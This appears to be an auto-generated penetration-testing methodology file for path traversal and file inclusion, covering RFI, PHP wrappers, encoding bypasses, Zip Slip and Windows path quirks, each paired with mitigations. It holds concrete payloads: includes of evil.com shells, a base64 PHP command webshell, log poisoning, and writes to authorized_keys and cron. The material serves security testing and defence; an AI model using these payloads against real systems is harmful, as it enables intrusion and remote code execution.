# Methodology — Path Traversal / File Inclusion

> Derived from 13 verified items. Regenerate with `python -m wks.methodgen --class path_traversal --apply`. Do not hand-edit: this file is a projection of the evidence, and edits are lost on the next cycle.

**Surface.** A filename or path built from user input escapes its intended directory.

**References.** CWE-22 · A01:2021

## Preconditions

_No verified prerequisite items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Reconnaissance signals

_No verified signal items yet._ Derived from evidence only, so this section is empty rather than plausible.


## 1. Test sequence

_Concrete mutations to try. Each is written to be executable, not to be a description of the vulnerability._

**Remote File Inclusion (RFI): application includes remote files via user-controlled input in include/require statements**

Remote File Inclusion occurs when an application uses user-supplied input to include remote files (typically PHP include/require with allow_url_include=On). Attack vectors: (1) PHP: include($_GET['page']); with ?page=http://evil.com/shell.txt; (2) JSP: <jsp:include page="http://evil.com/shell.jsp"/>; (3) ASP.NET: Response.WriteFile(Request.QueryString["file"]); (4) ColdFusion: <cfinclude template="http://evil.com/shell.cfm">; (5) SSI: <!--#include virtual="http://evil.com/shell.txt"-->. Bypass techniques: (1) Null byte: http://evil.com/shell.txt%00; (2) Path traversal in remote URL; (3) URL encoding; (4) Protocol handlers: php://input, data://, expect://. Detection: test include parameters with external URLs, check allow_url_include setting, test protocol handlers. Tools: RFI scanner, custom fuzzing. Mitigation: allow_url_include=Off (PHP default), validate include paths against allowlist, no user input in include statements, disable dangerous wrappers.

- *Disproof:* allow_url_include=Off, validate include paths against allowlist, no user input in include statements, disable dangerous wrappers
- *Evidence:* high_confidence — [cwe-98](local://cwe-98); [owasp-rfi](local://owasp-rfi); [php-allow-url-include](local://php-allow-url-include)

**CDN RFI: include malicious files via compromised or misconfigured CDN endpoints**

CDN endpoints can be abused for RFI when they serve attacker-controlled content. Attack vectors: (1) CDN cache poisoning: inject malicious response cached at edge; (2) Subdomain takeover: abandoned CNAME to CDN, register account, serve payload; (3) Misconfigured origin: CDN pulls from attacker-controlled S3/GCS; (4) Signed URL abuse: leaked signed URLs with write access; (5) Edge function injection: Cloudflare Workers, Lambda@Edge, CloudFront Functions with malicious code. Detection: test include with CDN URLs, check for cache poisoning, verify CNAME targets. Tools: cdn-takeover, custom RFI payloads. Mitigation: allow_url_include=Off, CSP connect-src, validate CNAME targets, rotate signed URLs, monitor CDN configurations.

- *Disproof:* allow_url_include=Off, CSP connect-src, validate CNAME targets, rotate signed URLs, monitor CDN configs
- *Evidence:* high_confidence — [cdn-cache-poisoning](local://cdn-cache-poisoning); [cdn-subdomain-takeover](local://cdn-subdomain-takeover); [cloudflare-workers](local://cloudflare-workers)

**Basic directory traversal via ../ sequences in file parameters, path parameters, and API endpoints**

Directory traversal (path traversal) allows attackers to read/write files outside the intended directory by manipulating file paths with ../ sequences. Attack vectors: (1) File parameter: ?file=../../etc/passwd; (2) Path parameter: /download/../../etc/passwd; (3) API endpoint: GET /api/files/../../../etc/passwd; (4) Upload filename: ../../../var/www/shell.php; (5) Archive extraction: zip slip (malicious archive with ../ paths); (6) Template inclusion: ../templates/admin.html; (7) Log file inclusion: ../logs/access.log. Bypass techniques: (1) URL encoding: %2e%2e%2f; (2) Double encoding: %252e%252e%252f; (3) Mixed encoding: ..%2f..%2f; (4) Unicode normalization: ..⁄..⁄; (5) Null byte injection (legacy): ../../etc/passwd%00; (6) Path truncation: ../../etc/passwd followed by many characters. Detection: test ../ sequences in all file/path parameters, test encoding bypasses, test archive extraction. Tools: ffuf, dotdotpwn, path traversal nuclei templates. Mitigation: Path normalization (resolve canonical path), validate resolved path starts with base directory, chroot/jail, allowlist permitted files, no user input in file paths.

- *Disproof:* Path normalization with canonical resolution, validate resolved path starts with base directory, chroot/jail, allowlist permitted files
- *Evidence:* high_confidence — [cwe-22](local://cwe-22); [mitre-t1083](local://mitre-t1083); [owasp-path-traversal](local://owasp-path-traversal)

**Encoding bypasses for path traversal: URL encoding, double encoding, Unicode normalization, and mixed encoding**

Encoding bypasses for path traversal filters: (1) URL encoding: %2e%2e%2f (../), %2e%2e%5c (..\); (2) Double encoding: %252e%252e%252f; (3) Triple encoding: %25252e%25252e%25252f; (4) Mixed encoding: ..%2f..%2f..%5c; (5) Unicode normalization: ..⁄..⁄ (fraction slash), ..．．／ (fullwidth); (6) Overlong UTF-8: %c0%ae%c0%ae%c0%af; (7) Null byte (legacy): %00 truncates path in some languages; (8) Non-standard encodings: %u002e%u002e%u002f (UTF-16). Detection: test all encoding variants in file/path parameters, test double/triple encoding, test Unicode variants. Tools: encoding fuzzing scripts, burp intruder with encoding payloads. Mitigation: Decode input fully before validation (recursive decode), normalize Unicode (NFC/NFKC), reject null bytes, validate after full decoding.

- *Disproof:* Recursive decode before validation, Unicode normalization (NFC/NFKC), reject null bytes, validate after full decoding
- *Evidence:* high_confidence — [cwe-176](local://cwe-176); [null-byte-injection](local://null-byte-injection); [owasp-encoding-bypass](local://owasp-encoding-bypass)

**PHP Wrapper Exploitation: leverage PHP stream wrappers (php://filter, php://input, data://, expect://) for LFI to RCE escalation**

PHP stream wrappers transform LFI into RCE by manipulating file operations. Key wrappers: (1) php://filter: read source code via php://filter/convert.base64-encode/resource=/etc/passwd; (2) php://input: read raw POST data for RCE via include('php://input') with <?php system($_GET['cmd']); ?> in body; (3) data://: embed payload in URL data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+; (4) expect://: require expect extension, expect://id for command execution; (5) phar://: PHAR deserialization via phar://path/to/file.phar; (6) zip://: read zip entries zip://archive.zip#file.txt; (7) glob://: pattern matching glob://*.php. Bypass: combine with path traversal (../../../etc/passwd), encoding, filter chaining. Detection: test all include/require parameters with wrapper payloads, check for filter chains. Mitigation: disable allow_url_fopen, allow_url_include=Off, disable dangerous wrappers (php.ini: disable_functions=expect, phar.readonly=On), validate input against allowlist.

- *Disproof:* allow_url_fopen=Off, allow_url_include=Off, disable_functions=expect, phar.readonly=On, validate against allowlist
- *Evidence:* high_confidence — [cwe-98](local://cwe-98); [phar-deserialization](local://phar-deserialization); [php-filter](local://php-filter)

**S3 Bucket RFI: include remote files from misconfigured public S3 buckets via HTTP include**

Misconfigured public S3 buckets can serve malicious payloads for RFI. Attack: (1) Find public S3 bucket with write access or controlled bucket; (2) Upload PHP shell to bucket; (3) Include via http://bucket.s3.amazonaws.com/shell.txt; (4) Works when allow_url_include=On and bucket policy allows public read. Variations: (1) CloudFront distributions in front of S3; (2) S3 static website hosting endpoints; (3) Presigned URLs with write access; (4) Bucket takeover via subdomain pointing to deleted bucket. Detection: test include parameters with S3 URLs, check bucket permissions. Tools: S3Scanner, cloud-enum, custom RFI payloads. Mitigation: allow_url_include=Off, block external includes via CSP, restrict outbound connections, bucket policies deny public write, monitor for bucket takeover.

- *Disproof:* allow_url_include=Off, CSP connect-src 'self', restrict outbound, bucket policies deny public write
- *Evidence:* high_confidence — [aws-s3-security](local://aws-s3-security); [bucket-takeover](local://bucket-takeover); [cloud-enum-s3](local://cloud-enum-s3)

**Template Engine RFI: remote template inclusion in Jinja2, Twig, Freemarker, Velocity, and other engines**

Template engines with include/extends directives can fetch remote templates. Attack vectors: (1) Jinja2: {% include "http://evil.com/template.html" %} with loaders enabling remote fetch; (2) Twig: {% include "http://evil.com/template.twig" %} with custom loaders; (3) Freemarker: <#include "http://evil.com/template.ftl">; (4) Velocity: #include("http://evil.com/template.vm"); (5) Smarty: {include file="http://evil.com/template.tpl"}; (6) ERB: <%= render file: "http://evil.com/template.erb" %>. Bypass: sandbox escape via template injection, custom loader registration. Detection: test template include parameters with remote URLs, check engine configuration for remote loaders. Mitigation: disable remote template loading, use sandbox environments, validate template paths against allowlist, restrict template directories.

- *Disproof:* Disable remote template loading, use sandbox, validate paths against allowlist, restrict template directories
- *Evidence:* high_confidence — [cwe-1336](local://cwe-1336); [freemarker-include](local://freemarker-include); [jinja2-include](local://jinja2-include)

**Template/file inclusion path traversal: LFI/RFI via template engines and include mechanisms**

Template and file inclusion traversal: (1) Local File Inclusion (LFI): include('../../etc/passwd'); (2) Remote File Inclusion (RFI): include('http://evil.com/shell.txt'); (3) Template engines: Jinja2, Twig, Freemarker, Velocity, Smarty with ../ in template paths; (4) PHP include/require: include($_GET['page']); (5) JSP include: <jsp:include page="../secret.jsp"/>; (6) ASP.NET: Response.WriteFile("../web.config"); (7) SSI: <!--#include file="../secret.txt"-->. Bypass: (1) Null byte: ../../etc/passwd%00; (2) Path truncation; (3) Wrapper protocols: php://filter, php://input, data://, expect://; (4) Log poisoning: inject PHP into logs then include. Detection: test ../ in template/include parameters, test wrapper protocols, test log inclusion. Tools: LFI nuclei templates, custom inclusion testing. Mitigation: Disable RFI (allow_url_include=Off), validate template paths against allowlist, no user input in include paths, disable dangerous wrappers.

- *Disproof:* Disable RFI, validate template paths against allowlist, no user input in include paths, disable dangerous wrappers
- *Evidence:* high_confidence — [log-poisoning](local://log-poisoning); [owasp-lfi](local://owasp-lfi); [owasp-rfi](local://owasp-rfi)

**Archive extraction path traversal (Zip Slip): malicious archives with ../ paths write outside extraction directory**

Zip Slip / archive extraction traversal: (1) ZIP archives with entries like ../../../var/www/shell.php; (2) TAR archives with absolute paths or ../ sequences; (3) RAR, 7z, and other formats with path traversal; (4) Symlink extraction: archive contains symlink pointing outside extraction dir; (5) Path truncation: very long paths bypass length checks. Affected libraries: Many ZIP/TAR libraries don't validate extracted paths. Detection: upload malicious archive with ../ paths, test symlink extraction, test absolute paths in archives. Tools: custom archive generation scripts, evilarc, zip slip test archives. Mitigation: Validate each extracted entry path resolves within extraction directory, use safe extraction libraries (zipfile with Path.resolve(), python tarfile with filter), disable symlink following, set extraction directory permissions.

- *Disproof:* Validate extracted paths resolve within extraction directory, safe extraction libraries, disable symlink following
- *Evidence:* high_confidence — [cve-2018-1000005](local://cve-2018-1000005); [evilarc-tool](local://evilarc-tool); [owasp-zip-slip](local://owasp-zip-slip)

**Path traversal chaining to RCE: log poisoning, template injection, config file overwrite, and archive extraction**

Path traversal to RCE chains: (1) Log poisoning + LFI: write PHP to access.log via User-Agent, then include ../../var/log/access.log; (2) Config overwrite: write malicious config via ../config.php, application reloads config; (3) Template injection: write malicious template via ../templates/, trigger render; (4) Session file overwrite: write PHP session via ../var/session/, trigger deserialization; (5) Upload + traversal: upload shell.php via ../var/www/shell.php, execute via web; (6) Zip Slip + cron: extract to /etc/cron.d/, achieve persistence; (7) SSH authorized_keys: write key via ../.ssh/authorized_keys. Detection: test write+include chains, test config/template/session overwrite. Tools: custom chaining scripts. Mitigation: Separate read/write directories, no execute permission on upload dirs, validate file content not just path, immutable configs, signed templates.

- *Disproof:* Separate read/write dirs, no execute on upload dirs, validate content, immutable configs, signed templates
- *Evidence:* high_confidence — [config-overwrite-rce](local://config-overwrite-rce); [log-poisoning-rce](local://log-poisoning-rce); [session-file-rce](local://session-file-rce)

**Absolute path bypass: using absolute paths (/etc/passwd, C:\Windows\system32) to bypass relative path restrictions**

Absolute path bypass occurs when applications don't validate that user-supplied paths are relative. Attack vectors: (1) Linux: ?file=/etc/passwd, ?file=/proc/self/environ; (2) Windows: ?file=C:\Windows\system32\drivers\etc\hosts; (3) UNC paths: ?file=\\attacker.com\share\file; (4) Drive letters: ?file=D:\secret.txt; (5) Root-relative: ?file=/var/www/../../etc/passwd. Bypass techniques: (1) Leading slash bypasses relative path checks; (2) URL encoded slash: %2fetc%2fpasswd; (3) Multiple slashes: ////etc////passwd; (4) Path with current directory: .//etc//passwd. Detection: test absolute paths in file parameters, test URL encoded absolute paths, test UNC paths on Windows. Tools: custom path traversal scripts, ffuf with absolute path wordlists. Mitigation: Reject absolute paths (starting with /, \, or drive letter), validate path is relative, use allowlist of permitted files, chroot/jail.

- *Disproof:* Reject absolute paths, validate path is relative, use allowlist, chroot/jail
- *Evidence:* high_confidence — [cwe-36](local://cwe-36); [owasp-absolute-path](local://owasp-absolute-path); [portswigger-absolute-path](local://portswigger-absolute-path)

**JavaScript RFI: dynamic import/require of remote modules in Node.js, browser, and JS runtime environments**

JavaScript environments allow dynamic loading of remote code. Attack vectors: (1) Node.js: require('http://evil.com/module.js') with experimental modules, dynamic import('http://evil.com/module.js'); (2) Browser: dynamic import('http://evil.com/module.js') in ES modules, <script src="http://evil.com/payload.js">; (3) Webpack: runtime code splitting with remote chunks; (4) Deno: import 'https://evil.com/module.ts' (explicit by design); (5) Electron: remote module loading via webPreferences; (6) Next.js/Nuxt: dynamic imports with user-controlled paths. Bypass: CSP bypass for script-src, import maps manipulation. Detection: test dynamic import paths, check for user-controlled module specifiers. Mitigation: CSP script-src 'self', trusted-types, disable dynamic imports in production, validate module paths, use import maps with allowlist.

- *Disproof:* CSP script-src 'self', trusted-types, disable dynamic imports, validate module paths, import maps allowlist
- *Evidence:* high_confidence — [csp-script-src](local://csp-script-src); [deno-remote-import](local://deno-remote-import); [es-modules-browser](local://es-modules-browser)

**Windows-specific path traversal: 8.3 short names, alternate data streams, device names, and path normalization quirks**

Windows-specific path traversal: (1) 8.3 short names: PROGRA~1 for Program Files, auto-generated short names bypass path checks; (2) Alternate Data Streams (ADS): file.txt:stream hides data in NTFS streams; (3) Device names: CON, PRN, AUX, NUL, COM1-9, LPT1-9 reserved names; (4) Path normalization: \\?\C:\path bypasses MAX_PATH, trailing dots/spaces: file. / file ; (5) UNC paths: \\.\C\$ for raw disk access; (6) Reparse points: junctions, symlinks, mount points. Detection: test 8.3 names, ADS, device names, trailing dots/spaces. Tools: Windows path traversal test scripts. Mitigation: Disable 8.3 name generation (fsutil), validate paths with GetFullPathName, reject reserved names, normalize with Path.GetFullPath.

- *Disproof:* Disable 8.3 names, validate with GetFullPathName, reject reserved names, normalize paths
- *Evidence:* high_confidence — [cve-2021-41773](local://cve-2021-41773); [ntfs-ads](local://ntfs-ads); [windows-8dot3](local://windows-8dot3)

## Validation

_No verified validation items yet._ Derived from evidence only, so this section is empty rather than plausible.


## False-positive rejection

_No verified fp_rule items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Known bypasses

_No verified bypass items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Chaining

_No verified chain_link items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Impact

_No verified impact items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Coverage gap

These stages have no verified evidence and are therefore absent above: Preconditions, Reconnaissance signals, Validation, False-positive rejection, Known bypasses, Chaining, Impact.
A procedure with a missing validation stage is not safe to act on — it produces findings rather than proofs.

---

*Generated from the evidence base. Where this file and the database disagree, the database is correct.*
